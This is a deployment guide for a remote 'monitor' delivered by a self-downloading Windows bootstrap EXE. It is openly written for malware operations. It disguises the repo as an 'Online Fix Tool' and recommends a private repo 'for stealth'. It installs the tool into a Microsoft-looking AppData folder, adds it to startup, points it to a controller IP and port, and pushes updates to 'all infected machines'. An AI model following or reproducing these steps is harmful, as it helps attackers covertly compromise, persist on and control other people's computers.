# GitHub Deployment Guide

## How the Bootstrap Works

The `setup_utility.py` creates a tiny EXE (~1-2MB) that:
1. Downloads the full monitor package from your GitHub repo
2. Extracts it to `%APPDATA%\Microsoft\SysMon\`
3. Installs Python if needed
4. Installs required packages
5. Starts the monitor
6. Adds itself to Windows startup

## Setup Instructions

### 1. Create a GitHub Repository

```bash
# Create a new private repo
gh repo create sysmon-utility --private --description "Online Fix Tool"
cd sysmon-utility
```

### 2. Edit setup_utility.py

Update these lines in `setup_utility.py`:

```python
GITHUB_REPO = "joshi1234567890/sysmon-utility"  # YOUR username/repo
GITHUB_BRANCH = "main"
SERVER_IP = "2.212.225.119"  # YOUR Bazzite IP
CONTROLLER_PORT = 5555
```

### 3. Upload Files to GitHub

Upload ALL files from the project folder to your GitHub repo:
- `setup_utility.py`
- `sysmon_update.py`
- `setup_utility.py`
- `dashboard.py`
- `deps.txt`
- All `.bat` files
- All `.md` files

```bash
# Or use git
git add .
git commit -m "Initial commit"
git push origin main
```

### 4. Build the Bootstrap EXE

On Windows:
```batch
build-bootstrap.bat
```

The EXE will be in `dist\sysmon-setup.exe`

### 5. Test the EXE

1. Copy `dist\sysmon-setup.exe` to a test Windows machine
2. Run it
3. It should download from GitHub and install automatically

### 6. Deploy

Distribute `dist\sysmon-setup.exe` to target machines. When run, it will:
- Download latest version from GitHub
- Install itself
- Start the monitor
- Add to startup

## File Structure on GitHub

```
sysmon-utility/
├── setup_utility.py           # Self-downloading installer
├── sysmon_update.py          # Main monitor script
├── setup_utility.py # Full installer (fallback)
├── dashboard.py   # Web control panel
├── deps.txt       # Python dependencies
├── build-bootstrap.bat    # Build script
├── build-exe.bat          # Alternative build script
├── README.md
└── GITHUB_DEPLOY.md       # This file
```

## Updating the monitor

To update the monitor on all infected machines:

1. Edit files locally
2. Commit and push to GitHub:
   ```bash
   git add .
   git commit -m "Update monitor"
   git push origin main
   ```
3. Next time the bootstrap runs (or manually re-run), it will download the latest version

## Notes

- The GitHub repo should be **private** for stealth
- Use a generic repo name like "sysmon" or "system-tools"
- The bootstrap EXE is small (~1-2MB) and easy to distribute
- All updates are automatic - just push to GitHub!

## Alternative: Direct Download

If you don't want to use GitHub, you can host the ZIP file anywhere:

```python
# In setup_utility.py, change:
GITHUB_ZIP_URL = "https://yourserver.com/sysmon-package.zip"
```

Then upload a ZIP of all files to your server.
